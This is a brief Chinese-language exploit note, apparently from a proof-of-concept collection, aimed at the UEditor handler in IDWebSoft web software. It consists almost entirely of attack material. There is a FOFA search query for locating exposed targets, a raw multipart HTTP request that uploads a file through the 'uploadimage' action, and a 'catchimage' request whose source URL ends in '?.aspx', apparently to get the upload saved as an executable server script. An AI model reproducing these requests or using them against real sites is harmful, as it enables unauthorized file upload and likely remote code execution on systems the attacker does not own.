# fofa 语句
```
web.body="idwebsoft"
```
# 文件上传
```
POST /IDWebsoft/JS/IDControls/UEditor/UEditorFillData.ashx?action=uploadimage HTTP/1.1

User-Agent: PostmanRuntime/7.42.0

Accept: */*

Host: host

Accept-Encoding: gzip, deflate

Connection: close

Content-Type: multipart/form-data; boundary=--------------------------224583795361117896791928

Content-Length: 1354

----------------------------224583795361117896791928

Content-Disposition: form-data; name="upfile"; filename="1.jpg"

Content-Type: image/png

1

----------------------------224583795361117896791928--
```
![](images/CleanShot2024-10-11at20.53.18@2x.png)
![](images/CleanShot2024-10-11at20.54.03@2x.png)
# 文件拉取
```
POST /IDWebSoft/JS/IDControls/UEditor/UEditorFillData.ashx?action=catchimage HTTP/1.1

Host: host

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:130.0) Gecko/20100101 Firefox/130.0

Content-Type:application/x-www-form-urlencoded

Content-Length: 115

source[]=http://host/IDWebSoft/Accessary/2024/09/FTBUpload/Image/6386304920707012904760118.jpg?.aspx
```
![](images/CleanShot2024-10-11at20.54.34@2x.png)

